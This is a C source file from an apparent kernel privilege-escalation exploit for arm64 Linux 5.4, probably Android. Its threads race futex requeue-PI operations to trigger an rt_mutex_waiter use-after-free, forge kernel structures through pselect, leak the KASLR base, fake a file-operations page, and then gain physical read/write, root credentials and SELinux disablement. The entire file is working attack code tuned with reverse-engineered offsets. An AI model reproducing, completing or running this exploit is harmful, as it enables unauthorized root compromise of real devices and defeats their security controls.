#include "common.h"

uint32_t f_wait;
uint32_t f_pi_target;
uint32_t f_pi_chain;
uint32_t f_pi_own;
atomic_int pi_owner_ready;
atomic_int pi_forge_armed;
/* Shared user `ex` watched by pi_walker_thread. 64-byte aligned: the
 * kernel's 0x28-byte set_fd_set(exp, res_ex) copy only touches its first
 * cacheline, with no false sharing against the flags below. */
fd_set pselect54_shared_ex __attribute__((aligned(64)));
atomic_int pi_waiter_ready;
atomic_int pi_walk_entered;
atomic_int pi_walk_done;
atomic_int waiter_ready;
atomic_int waiter_waiting;
atomic_int owner_started;
atomic_int owner_chain_done;
atomic_int route_done;
atomic_int waiter_tid;
atomic_int owner_tid;
atomic_int punch_consume_go;
atomic_int punch_consume_stop;
atomic_int consumer_calls;
atomic_int consumer_success;
atomic_int main_route_delay_usec;
atomic_int pipe_prepare_request;
atomic_int pipe_prepare_done;
int memfd_leak;

void *waiter_thread(void *arg __attribute__((unused))) {
  disable_rseq_for_thread();
  /* Sole occupant of PI_WAITER_CORE while the forged waiter is live. */
  pin_to_core(PI_WAITER_CORE);

  int tid = (int)syscall(SYS_gettid);
  atomic_store(&waiter_tid, tid);

  if (futex_op(&f_pi_chain, FUTEX_LOCK_PI, 0, NULL, NULL, 0) != 0) {
    pr_error("waiter lock chain errno=%d\n", errno);
  }

  atomic_store(&waiter_ready, 1);
  while (!atomic_load(&owner_started)) {
    usleep(1000);
  }

  struct timespec timeout;
  SYSCHK(clock_gettime(CLOCK_MONOTONIC, &timeout));
  timeout.tv_sec += ROUTE_WAIT_SECONDS;

  atomic_store(&waiter_waiting, 1);
  errno = 0;
  long wr_ret = futex_op(&f_wait, FUTEX_WAIT_REQUEUE_PI, 0, &timeout,
                         &f_pi_target, 0);
  pr_info("pi_route wait_requeue ret=%ld errno=%d tid=%d "
          "f_wait=%08x f_pi_target=%08x\n",
          wr_ret, errno, tid, f_wait, f_pi_target);

  /* Linux 5.4.276 stack geometry (IDA):
   *   __arm64_sys_futex 0x24b744 (frame 0x90) -> do_futex 0x2425a4 (0x20)
   *   -> futex_wait_requeue_pi 0x246d40 (0x1a0): rt_waiter v98 at
   *   xsp+0x90 = SP0-0x1C0.  (futex_wait_restart 0x24b6c0 is NOT the
   *   syscall entry; the earlier SP0-0x150 figure came from that mix-up.)
   *   __arm64_sys_pselect6 0x4a4438 (0x10) -> __do_sys_pselect6 0x4a4468
   *   (0x90) -> core_sys_select 0x4a30e8 (0x1c0): stack_fds = SP0-0x210,
   *   with nfds=320 size=0x28: fds.ex = SP0-0x1C0 (waiter+0x00) and
   *   fds.res_in = SP0-0x198 (waiter+0x28). pselect forges the entire
   *   rt_mutex_waiter: ex -> tree_entry, res_in (readable fd bitmap)
   *   -> lock/prio.
   * After pselect returns NO syscall may run here: the forged waiter lives
   * only in this thread's kernel stack until the walker's chain walk
   * consumes it through ->pi_blocked_on (FUTEX_LOCK_PI -> task_blocks_on_
   * rt_mutex -> rt_mutex_adjust_prio_chain, chwalk=1). */
  if (getenv("PI_ROUTE") && getenv("PI_ROUTE")[0] &&
      strcmp(getenv("PI_ROUTE"), "0") != 0) {
    errno = 0;
    long own = futex_op(&f_pi_own, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    if (own != 0) {
      pr_error("pi_route owner lock errno=%d\n", errno);
    }
    pr_info("pi_route own ret=%ld errno=%d f_pi_own=%08x f_pi_chain=%08x "
            "f_wait=%08x f_pi_target=%08x\n",
            own, errno, f_pi_own, f_pi_chain, f_wait, f_pi_target);
    int forge = pselect54_forge_waiter();
    if (forge != 0) {
      pr_error("pselect54 forge failed errno=%d\n", forge < 0 ? -forge : forge);
    }
    atomic_store(&pi_owner_ready, 1);
    while (!atomic_load(&route_done)) {
      __asm__ volatile("yield" ::: "memory");
    }
    /* route_done is set by main once the CFI stage is done. */
    futex_op(&f_pi_own, FUTEX_UNLOCK_PI, 0, NULL, NULL, 0);
  } else {
    do_pselect_fake_lock_route();
    atomic_store(&route_done, 1);
  }

  futex_op(&f_pi_chain, FUTEX_UNLOCK_PI, 0, NULL, NULL, 0);
  while (!atomic_load(&owner_chain_done)) {
    usleep(1000);
  }
  return NULL;
}

void *owner_thread(void *arg __attribute__((unused))) {
  disable_rseq_for_thread();
  pin_to_core(PI_OWNER_CORE);
  atomic_store(&owner_tid, (int)syscall(SYS_gettid));

  if (!getenv("PI_NO_TARGET_LOCK")) {
    long lock_target = futex_op(&f_pi_target, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    if (lock_target != 0) {
      pr_error("owner lock target errno=%d\n", errno);
    }
  }

  while (!atomic_load(&waiter_ready)) {
    usleep(1000);
  }

  atomic_store(&owner_started, 1);
  /* Lower this thread's priority so its PI waiter on f_pi_chain (W_O) gets
   * prio 139 in waiter_thread->pi_waiters. The chain walk later compares
   * orig_waiter (walker, prio 120) against rb_leftmost(owner->pi_waiters);
   * with W_O at 139 the walker's waiter becomes rb_leftmost and the
   * v14 accumulator of rt_mutex_adjust_prio_chain stays 1. */
  if (!getenv("PI_NO_NICE")) {
    setpriority(PRIO_PROCESS, 0, 19);
    errno = 0;
    long np = syscall(SYS_getpriority, PRIO_PROCESS, 0);
    pr_info("pi_route owner nice=%ld errno=%d tid=%d\n",
            20 - np, errno, (int)syscall(SYS_gettid));
  }
  futex_op(&f_pi_chain, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
  atomic_store(&owner_chain_done, 1);

  for (;;) {
    sleep(1);
  }
}

/* Enqueue a real PI waiter on f_pi_own so owner->pi_waiters.rb_root is
 * non-NULL (required by 5.4 rt_mutex_adjust_prio_chain when orig_waiter != NULL). */
/* Optional extra PI waiter. In 5.4, rt_mutex_adjust_prio_chain() ANDs its
 * v9 accumulator with (orig_waiter == top_waiter(task)) on every iteration.
 * An extra waiter that wins rb_leftmost makes v9=0 and skips the rb_erase
 * write gadget entirely, so this thread is disabled unless explicitly asked. */
static void *pi_waiter_thread(void *arg __attribute__((unused))) {
  disable_rseq_for_thread();
  pin_to_core(PI_EXTRA_CORE);
  while (!atomic_load(&pi_owner_ready) && !atomic_load(&pi_walk_done)) {
    usleep(1000);
  }
  if (!atomic_load(&pi_owner_ready)) {
    return NULL;
  }
  setpriority(PRIO_PROCESS, 0, 19);
  atomic_store(&pi_waiter_ready, 1);
  errno = 0;
  long ret = futex_op(&f_pi_own, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
  pr_info("pi_route waiter lock ret=%ld errno=%d\n", ret, errno);
  return NULL;
}

static void *pi_walker_thread(void *arg __attribute__((unused))) {
  disable_rseq_for_thread();
  /* Different CPU from the waiter: it spins, sees pi_owner_ready within a
   * cache-coherence round trip and enters FUTEX_LOCK_PI while the waiter
   * thread has not been scheduled out (no schedule() on its stack). */
  pin_to_core(PI_WALKER_CORE);
  /* Keep every env scan, syscall and log outside the critical window
   * between pi_owner_ready and FUTEX_LOCK_PI (it only delays the chain walk
   * and widens the window where the waiter stack can be clobbered). */
  const char *pi_route = getenv("PI_ROUTE");
  int direct_uaf = pi_route && strcmp(pi_route, "2") == 0;
  int extra_waiter = direct_uaf || (getenv("PI_EXTRA_WAITER") &&
                     getenv("PI_EXTRA_WAITER")[0] &&
                     strcmp(getenv("PI_EXTRA_WAITER"), "0") != 0);
  int no_walker = getenv("PI_NO_WALKER") != NULL;
  errno = 0;
  long wnp = syscall(SYS_getpriority, PRIO_PROCESS, 0);
  pr_info("pi_route walker nice=%ld tid=%d\n", 20 - wnp,
          (int)syscall(SYS_gettid));
  /* Early trigger via the shared ex fd_set. waiter_thread releases
   * pi_forge_armed after filling pselect54_shared_ex with the forged ex
   * pattern and arming all fds. We then spin until core_sys_select's
   * set_fd_set(exp, fds.res_ex) zeroes word 0: IDA 0x4a33b8 copies res_in
   * BEFORE 0x4a33e0 copies res_ex, so at that instant the 0x50-byte forged
   * rt_mutex_waiter (fds.ex + fds.res_in at SP0-0x1C0..SP0-0x170) is
   * complete and pselect has not returned to EL0 yet. pi_owner_ready is
   * kept as fallback (forge failed early / copies skipped on error); the
   * wait is bounded to 100 ms. */
  int forge_armed = 0;
  uint64_t spins = 0;
  struct timespec t_start, t_now;
  SYSCHK(clock_gettime(CLOCK_MONOTONIC, &t_start));
  while (!atomic_load(&pi_walk_done) && !atomic_load(&pi_owner_ready) &&
         !atomic_load(&pi_forge_armed)) {
    if ((++spins & 0xFFFFF) == 0 &&
        (clock_gettime(CLOCK_MONOTONIC, &t_now) != 0 ||
         (t_now.tv_sec - t_start.tv_sec) * 1000 +
         (t_now.tv_nsec - t_start.tv_nsec) / 1000000 >= 100)) {
      break;
    }
    __asm__ volatile("yield" ::: "memory");
  }
  forge_armed = atomic_load(&pi_forge_armed);
  if (!atomic_load(&pi_walk_done) && !atomic_load(&pi_owner_ready) &&
      forge_armed) {
    spins = 0;
    while (!atomic_load(&pi_walk_done) && !atomic_load(&pi_owner_ready) &&
           __atomic_load_n((const uint64_t *)&pselect54_shared_ex,
                           __ATOMIC_ACQUIRE) != 0) {
      if ((++spins & 0xFFFFF) == 0 &&
          (clock_gettime(CLOCK_MONOTONIC, &t_now) != 0 ||
           (t_now.tv_sec - t_start.tv_sec) * 1000 +
           (t_now.tv_nsec - t_start.tv_nsec) / 1000000 >= 100)) {
        break;
      }
      __asm__ volatile("yield" ::: "memory");
    }
  }
  if (atomic_load(&pi_walk_done)) {
    return NULL;
  }
  if (!atomic_load(&pi_owner_ready) &&
      !(forge_armed &&
        __atomic_load_n((const uint64_t *)&pselect54_shared_ex,
                        __ATOMIC_ACQUIRE) == 0)) {
    /* Timeout without early trigger: fall back to the old owner_ready wait. */
    while (!atomic_load(&pi_owner_ready) && !atomic_load(&pi_walk_done)) {
      __asm__ volatile("yield" ::: "memory");
    }
    if (!atomic_load(&pi_owner_ready)) {
      atomic_store(&pi_walk_done, 1);
      return NULL;
    }
  }
  if (no_walker) {
    atomic_store(&pi_walk_done, 1);
    return NULL;
  }
  if (extra_waiter) {
    while (!atomic_load(&pi_waiter_ready) && !atomic_load(&pi_walk_done)) {
      usleep(1000);
    }
    if (!atomic_load(&pi_waiter_ready)) {
      return NULL;
    }
    /* Let the lower-priority extra waiter occupy owner->pi_waiters.rb_root
     * so task_blocks_on_rt_mutex() sees rb_root != new_waiter and reaches
     * rb_erase(&owner->pi_blocked_on->pi_tree_entry, &owner->pi_waiters). */
    usleep(20000);
  }
  /* Default PI_ROUTE=1 path: only vDSO clock_gettime, the entered flag and
   * FUTEX_LOCK_PI remain after pi_owner_ready. */
  struct timespec t0, t1;
  SYSCHK(clock_gettime(CLOCK_MONOTONIC, &t0));
  unsigned val_before = f_pi_own;
  atomic_store(&pi_walk_entered, 1);
  errno = 0;
  long ret = futex_op(&f_pi_own, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
  int saved_errno = errno;
  SYSCHK(clock_gettime(CLOCK_MONOTONIC, &t1));
  long dt_ms = (t1.tv_sec - t0.tv_sec) * 1000 +
               (t1.tv_nsec - t0.tv_nsec) / 1000000;
  pr_info("pi_route walker lock ret=%ld errno=%d f_pi_own_before=%08x "
          "after=%08x dt_ms=%ld\n",
          ret, saved_errno, val_before, f_pi_own, dt_ms);
  atomic_store(&pi_walk_done, 1);
  return NULL;
}

void *consumer_thread(void *arg __attribute__((unused))) {
  disable_rseq_for_thread();
  pin_to_core(CONSUMER_CORE);

  int seen = 0;

  while (!atomic_load(&punch_consume_stop)) {
    int seq = atomic_load(&punch_consume_go);
    if (seq == 0 || seq == seen) {
      __asm__ volatile("yield" ::: "memory");
      continue;
    }

    seen = seq;
    int tid = atomic_load(&waiter_tid);
    int calls_this_seq = 0;
    while (!atomic_load(&punch_consume_stop) &&
           atomic_load(&punch_consume_go) == seq) {
      if (atomic_load(&punch_consume_stop) ||
          atomic_load(&punch_consume_go) != seq) {
        continue;
      }
      int delay_usec = atomic_load(&main_route_delay_usec);
      if (delay_usec > 0) {
        usleep((useconds_t)delay_usec);
      }
      for (int burst = 0; burst < PSELECT_CONSUMER_BURST_CALLS; burst++) {
        if (atomic_load(&punch_consume_stop) ||
            atomic_load(&punch_consume_go) != seq) {
          break;
        }
        atomic_fetch_add(&consumer_calls, 1);
        int consumer_nice = PSELECT_CONSUMER_NICE;
        errno = 0;
        long sched_ret = sched_setattr_tid(tid, consumer_nice);
        if (sched_ret == 0) {
          atomic_fetch_add(&consumer_success, 1);
        }
        calls_this_seq++;
        if (calls_this_seq >= CONSUMER_MAX_CALLS) {
          atomic_store(&punch_consume_go, 0);
          break;
        }
      }
    }
  }

  return NULL;
}

void reset_main_route_state(void) {
  f_wait = 0;
  f_pi_target = 0;
  f_pi_chain = 0;
  f_pi_own = 0;
  atomic_store(&pi_owner_ready, 0);
  atomic_store(&pi_forge_armed, 0);
  FD_ZERO(&pselect54_shared_ex);
  atomic_store(&pi_waiter_ready, 0);
  atomic_store(&pi_walk_entered, 0);
  atomic_store(&pi_walk_done, 0);
  atomic_store(&waiter_ready, 0);
  atomic_store(&waiter_waiting, 0);
  atomic_store(&owner_started, 0);
  atomic_store(&owner_chain_done, 0);
  atomic_store(&route_done, 0);
  atomic_store(&waiter_tid, 0);
  atomic_store(&owner_tid, 0);
  atomic_store(&punch_consume_go, 0);
  atomic_store(&punch_consume_stop, 0);
  atomic_store(&consumer_calls, 0);
  atomic_store(&consumer_success, 0);
  atomic_store(&main_route_delay_usec, PSELECT_ENTER_DELAY_USEC);
  atomic_store(&pipe_prepare_request, 0);
  atomic_store(&pipe_prepare_done, 0);
  cfi_last_step = 0;
  cfi_last_errno = 0;
}

void run_main_route_threads(void) {
  reset_main_route_state();

  pthread_t waiter;
  pthread_t owner;
  pthread_t consumer;
  pthread_t pi_waiter;
  pthread_t pi_walker;
  SYSCHK(pthread_create(&waiter, NULL, waiter_thread, NULL));
  SYSCHK(pthread_create(&owner, NULL, owner_thread, NULL));
  SYSCHK(pthread_create(&consumer, NULL, consumer_thread, NULL));
  int use_pi_route = getenv("PI_ROUTE") && getenv("PI_ROUTE")[0] &&
                     strcmp(getenv("PI_ROUTE"), "0") != 0;
  if (use_pi_route) {
    const char *pi_route = getenv("PI_ROUTE");
    int direct_uaf = pi_route && strcmp(pi_route, "2") == 0;
    int extra_waiter = direct_uaf || (getenv("PI_EXTRA_WAITER") &&
                       getenv("PI_EXTRA_WAITER")[0] &&
                       strcmp(getenv("PI_EXTRA_WAITER"), "0") != 0);
    if (extra_waiter) {
      SYSCHK(pthread_create(&pi_waiter, NULL, pi_waiter_thread, NULL));
    }
    SYSCHK(pthread_create(&pi_walker, NULL, pi_walker_thread, NULL));
    /* Every waiter/walker/owner thread has its own CPU now; move main off
     * PI_WAITER_CORE so its usleep() wakeups never request a reschedule on
     * the waiter thread and wipe the forged waiter with schedule() frames. */
    pin_to_core(PI_MAIN_CORE);
  }

  while (!atomic_load(&waiter_waiting) || !atomic_load(&owner_started)) {
    usleep(1000);
  }

  usleep(100000);
  long cr_ret = -1;
  /* IDA sub_242EE4 (line 461): EAGAIN fires when *f_wait != val3.
   * In this 5.4 kernel futex_wait_requeue_pi() (sub_246D40) never sets
   * FUTEX_WAITERS on uaddr1, so cmpval must be 0. Retry while the waiter
   * has not yet parked in the hb. */
  int cmp_debug = getenv("CMP_DEBUG") != NULL;
  for (int tries = 0; tries < 1200; tries++) {
    errno = 0;
    cr_ret = futex_op(&f_wait, FUTEX_CMP_REQUEUE_PI, 1, (void *)1,
                      &f_pi_target, 0);
    if (cmp_debug && (tries < 8 || cr_ret == 0 || errno != EAGAIN)) {
      pr_info("cmp try=%d ret=%ld errno=%d f_wait=%08x f_pi_target=%08x "
              "main=%d owner=%d waiter=%d\n",
              tries, cr_ret, errno, f_wait, f_pi_target,
              (int)syscall(SYS_gettid), atomic_load(&owner_tid),
              atomic_load(&waiter_tid));
    }
    if (cr_ret == 0 || errno != EAGAIN) {
      break;
    }
    usleep(5000);
  }
  pr_info("pi_route cmp_requeue ret=%ld errno=%d f_wait=%08x\n",
          cr_ret, errno, f_wait);
  if (getenv("PI_PROBE_CHAIN") && cr_ret != 0 && errno == EDEADLK) {
    /* Diagnostic: while the waiter is still asleep in futex_wait_queue_me,
     * block on f_pi_chain (owned by waiter_thread). If waiter_thread's
     * ->pi_blocked_on still points at its stack rt_waiter (the GhostLock
     * UAF), task_blocks_on_rt_mutex runs the chain walk with task=waiter
     * and returns -EDEADLK (errno 35). If it is 0, this call blocks. */
    usleep(20000);
    errno = 0;
    long pr_ret = futex_op(&f_pi_chain, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    pr_info("pi_probe_chain ret=%ld errno=%d\n", pr_ret, errno);
  }

  int pi_route_mode = getenv("PI_ROUTE") && getenv("PI_ROUTE")[0] &&
                      strcmp(getenv("PI_ROUTE"), "0") != 0;
  int main_cfi_tries = 0;
  while (!atomic_load(&route_done)) {
    if (atomic_exchange(&pipe_prepare_request, 0)) {
      pipebuf_page_base = prepare_pipe_buffer_page();
      atomic_store(&pipe_prepare_done, 1);
    }
    if (pi_route_mode && atomic_load(&pi_owner_ready) &&
        !atomic_load(&cfi_stage_done)) {
      /* waiter_thread has returned from pselect54 and its kernel stack
       * holds the forged rt_mutex_waiter; the walker consumes it via
       * FUTEX_LOCK_PI(f_pi_own) right after pi_owner_ready. Give it time,
       * then run the CFI stage from this thread (waiter_thread must stay
       * syscall-free while the waiter is live). */
      usleep(50000);
      main_cfi_tries++;
      if (getenv("PI_NO_MAIN_CFI")) {
        pr_info("pi_route main cfi skipped try=%d\n", main_cfi_tries);
        if (main_cfi_tries >= 20) {
          break;
        }
        continue;
      }
      if (try_cfi_stage()) {
        pr_info("pi_route main cfi ok try=%d\n", main_cfi_tries);
        break;
      }
      pr_info("pi_route main cfi miss try=%d step=%d errno=%d\n",
              main_cfi_tries, cfi_last_step, cfi_last_errno);
      if (main_cfi_tries >= 20) {
        pr_warning("pi_route main cfi giving up after %d tries\n",
                   main_cfi_tries);
        break;
      }
      continue;
    }
    usleep(10000);
  }
  atomic_store(&route_done, 1);
  if (use_pi_route) {
    /* Do not let main return into toybox's exit_group while the walker or the
     * owner thread are still inside futex_lock_pi over the waiter thread's
     * locks: a SIGKILL delivered to waiter_thread before FUTEX_UNLOCK_PI pokes
     * the signal frame into the forged waiter and the walker's cleanup chain
     * faults (hunt12_c3_i2). Bounded wait. */
    for (int i = 0; i < 300; i++) {
      if (atomic_load(&pi_walk_done) && atomic_load(&owner_chain_done)) {
        break;
      }
      usleep(10000);
    }
  }
}

int opt_disabled_selinux;
int opt_keep_selinux_context;
int opt_patch_self;

static int env_truthy_default(const char *name, int def) {
  const char *env = getenv(name);
  if (!env || !env[0]) {
    return def;
  }
  return strcmp(env, "0") != 0 && strcasecmp(env, "false") != 0 &&
         strcasecmp(env, "no") != 0;
}

static int env_truthy(const char *name) {
  return env_truthy_default(name, 0);
}

int run_exploit(int argc, char **argv) {
  opt_disabled_selinux = env_truthy_default("DISABLE_SELINUX", 1);
  opt_keep_selinux_context = env_truthy("ROOT_KEEP_CONTEXT");
  opt_patch_self = env_truthy_default("ROOT_PATCH_SELF", 1);
  for (int i = 1; i < argc; i++) {
    if (strcmp(argv[i], "--disabled-selinux") == 0) {
      opt_disabled_selinux = 1;
    } else if (strcmp(argv[i], "--keep-selinux-context") == 0) {
      opt_keep_selinux_context = 1;
    } else if (strcmp(argv[i], "--patch-self") == 0) {
      opt_patch_self = 1;
    }
  }

  disable_rseq_for_thread();
  set_unbuffer();
  set_limit();
  log_startup_context();
  init_ashmem_path();

  pin_to_core(CORE);
  uint64_t text_base = perf_leak_text_base();
  if (text_base) {
    kaslr_base = text_base;
    kaslr_slide = kaslr_base - KIMAGE_TEXT_BASE;
    kaslr_done = 1;
    pr_success("text-base-ok pid=%d text=%016llx slide=%016llx (perf)\n",
               getpid(), (unsigned long long)kaslr_base,
               (unsigned long long)kaslr_slide);
  } else if (!slide_leak_kernel_base()) {
    pr_error("kaslr leak failed\n");
    return 1;
  }
  if (env_truthy("SLIDE_ONLY")) {
    pr_success("slide-only done base=%016zx slide=%016zx\n",
               kaslr_base, kaslr_slide);
    return 0;
  }

  pin_to_core(CORE);
  page_base = prepare_good_kernel_page(PAGE_PAYLOAD_FOPS);
  if (page_base) {
    /* Single-threaded here: fork a keeper that inherits the reclaim
     * socketpair so the payload page (fake_fops) is never freed. */
    keep_reclaim_sockets_alive();
  }
  if (env_truthy("STOP_AFTER_PAGE")) {
    pr_info("stop-after-page page_base=%016zx fake_lock=%016zx fake_w0=%016zx "
            "fake_task=%016zx fake_fops=%016zx\n",
            page_base, fake_lock, fake_w0, fake_task, fake_fops);
    if (env_truthy("CHECK_PAGE") && page_base) {
      int fd = open_ashmem_device();
      uint64_t got = 0;
      ssize_t rb = configfs_read_once(
          fd, fake_fops + FOPS_OPEN_OFF, &got, sizeof(got));
      pr_info("check-page fd=%d rb=%zd got=%016llx want=%016llx\n",
              fd, rb, (unsigned long long)got,
              (unsigned long long)text_addr(ASHMEM_OPEN));
      uint64_t misc = 0;
      ssize_t mrb = configfs_read_once(
          fd, data_addr(ASHMEM_MISC_FOPS), &misc, sizeof(misc));
      uint64_t openptr = 0;
      ssize_t orb = configfs_read_once(
          fd, canon_addr(ASHMEM_FOPS) + FOPS_OPEN_OFF, &openptr, sizeof(openptr));
      pr_info("check-control misc rb=%zd got=%016llx | ashmem_fops.open "
              "rb=%zd got=%016llx want=%016llx errno=%d\n",
              mrb, (unsigned long long)misc, orb,
              (unsigned long long)openptr,
              (unsigned long long)text_addr(ASHMEM_OPEN), errno);
      if (fd >= 0) {
        close(fd);
      }
    }
    return page_base ? 0 : 1;
  }

  run_main_route_threads();

  pr_success("pipe-physrw-summary pid=%d done=%d root=%d kaslr=%d base=%016zx slide=%016zx\n",
             getpid(), atomic_load(&cfi_stage_done), root_child_done,
             kaslr_done, kaslr_base, kaslr_slide);
  pr_success("pipe physrw pid=%d done=%d root=%d kaslr=%d read_ok=%d "
             "write_ok=%d rw64=%d/%d uid=%u->%u sid=%u/%u->%u/%u "
             "selinux=%u->%u setgid=%d setuid=%d setenforce=%d/%d\n",
             getpid(), atomic_load(&cfi_stage_done), root_child_done, kaslr_done,
             physrw_read_ok, physrw_write_ok, physrw_read64_ok, physrw_write64_ok,
             root_uid_before, root_uid_after, cred_sid_before, real_cred_sid_before,
             cred_sid_after, real_cred_sid_after, selinux_before, selinux_after,
             setgid_ret, setuid_ret, setenforce_ret, setenforce_errno);
  if (pipe_prepare_child > 0) {
    if (kill(pipe_prepare_child, SIGKILL) != 0) {
      pr_warning("cleanup kill pipe_prepare_child=%d failed errno=%d\n",
                 pipe_prepare_child, errno);
    } else {
      while (waitpid(pipe_prepare_child, NULL, 0) < 0 && errno == EINTR) {
      }
    }
  }
  const char *sleep_env = getenv("ROOT_EXIT_SLEEP");
  if (sleep_env && sleep_env[0]) {
    int sleep_secs = atoi(sleep_env);
    if (sleep_secs > 0 && sleep_secs < 300) {
      sleep((unsigned int)sleep_secs);
    }
  }
  return 0;
}
